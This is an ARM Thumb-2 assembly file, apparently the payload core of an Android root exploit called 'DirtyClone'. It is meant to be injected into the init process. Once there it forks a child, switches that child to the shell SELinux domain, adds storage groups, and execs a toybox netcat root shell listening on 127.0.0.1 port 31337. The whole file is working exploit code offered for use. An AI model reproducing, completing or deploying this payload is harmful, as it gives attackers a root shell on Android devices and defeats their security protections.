/* DirtyClone init-side relay core for 32-bit ARM Android.
 *
 * This is deliberately a compact Thumb-2 payload.  It runs in init, forks a
 * normal child, requests the shell SELinux domain, adds the shared-storage
 * groups, and execs toybox netcat as a loopback root shell listener.  The
 * native writer supplies the target function's Thumb prologue and epilogue.
 */

    .syntax unified
    .arch armv7-a
    .thumb
    .text
    .global dc_core_start
    .global dc_core_end

dc_core_start:
    b       dc_code

dc_attr_exec:
    .asciz  "/proc/self/attr/exec"
    .balign 2
dc_shell_ctx:
    .asciz  "u:r:shell:s0"
    .balign 2
dc_sh_path:
    .asciz  "/system/bin/sh"
    .balign 2
dc_sh_c:
    .asciz  "-c"
    .balign 2
dc_shell_cmd:
    .asciz  "nc -L -s 127.0.0.1 -p 31337 sh -l"
    .balign 2
dc_path_env:
    .asciz  "PATH=/system/bin"
    .balign 2

dc_code:
    /* getuid() == 0 and gettid() == 1 identify init. */
    movs    r7, #24                 /* __NR_getuid */
    svc     #0
    cmp     r0, #0
    bne     dc_out
    movs    r7, #224                /* __NR_gettid */
    svc     #0
    cmp     r0, #1
    bne     dc_out

    /* clone(SIGCHLD, 0, 0, 0, 0); parent returns through the target epilogue. */
    movs    r0, #17                /* SIGCHLD */
    movs    r1, #0
    movs    r2, #0
    movs    r3, #0
    movs    r4, #0
    movs    r7, #120               /* __NR_clone */
    svc     #0
    cmp     r0, #0
    bne     dc_out

    /* Scratch space also holds the inherited supplementary groups. */
    sub     sp, #320
    movs    r0, #64
    add     r1, sp, #32
    movs    r7, #80                /* __NR_getgroups */
    svc     #0
    cmp     r0, #64
    bhi     dc_groups_ready
    add     r2, sp, #32
    add     r2, r2, r0, lsl #2
    movw    r3, #9997               /* AID_EVERYBODY */
    str     r3, [r2]
    movw    r3, #1015               /* AID_SDCARD_RW */
    str     r3, [r2, #4]
    adds    r0, #2
    add     r1, sp, #32
    movs    r7, #81                /* __NR_setgroups */
    svc     #0

dc_groups_ready:
    /* Transition the child to the shell SELinux domain before exec. */
    movw    r0, #0xff9c            /* AT_FDCWD (-100) */
    movt    r0, #0xffff
    adr     r1, dc_attr_exec
    movs    r2, #1                 /* O_WRONLY */
    movt    r2, #8                 /* | O_CLOEXEC */
    movs    r3, #0
    movw    r7, #322               /* __NR_openat */
    svc     #0
    cmp     r0, #0
    bmi     dc_after_attr
    mov     r4, r0
    adr     r1, dc_shell_ctx
    movs    r2, #12
    mov     r0, r4
    movs    r7, #4                 /* __NR_write */
    svc     #0
    mov     r0, r4
    movs    r7, #6                 /* __NR_close */
    svc     #0

dc_after_attr:
    /* Build argv/envp in the scratch area and exec /system/bin/sh -c ... . */
    adr     r4, dc_sh_path
    str     r4, [sp]
    adr     r4, dc_sh_c
    str     r4, [sp, #4]
    adr     r4, dc_shell_cmd
    str     r4, [sp, #8]
    movs    r4, #0
    str     r4, [sp, #12]
    adr     r4, dc_path_env
    str     r4, [sp, #16]
    movs    r4, #0
    str     r4, [sp, #20]
    adr     r0, dc_sh_path
    mov     r1, sp
    add     r2, sp, #16
    movs    r7, #11                /* __NR_execve */
    svc     #0
    movs    r0, #127
    movs    r7, #1                /* __NR_exit */
    svc     #0

dc_out:
    /* generated Thumb epilogue + return are appended by dirtyclone.c */

dc_core_end:
    .balign 2
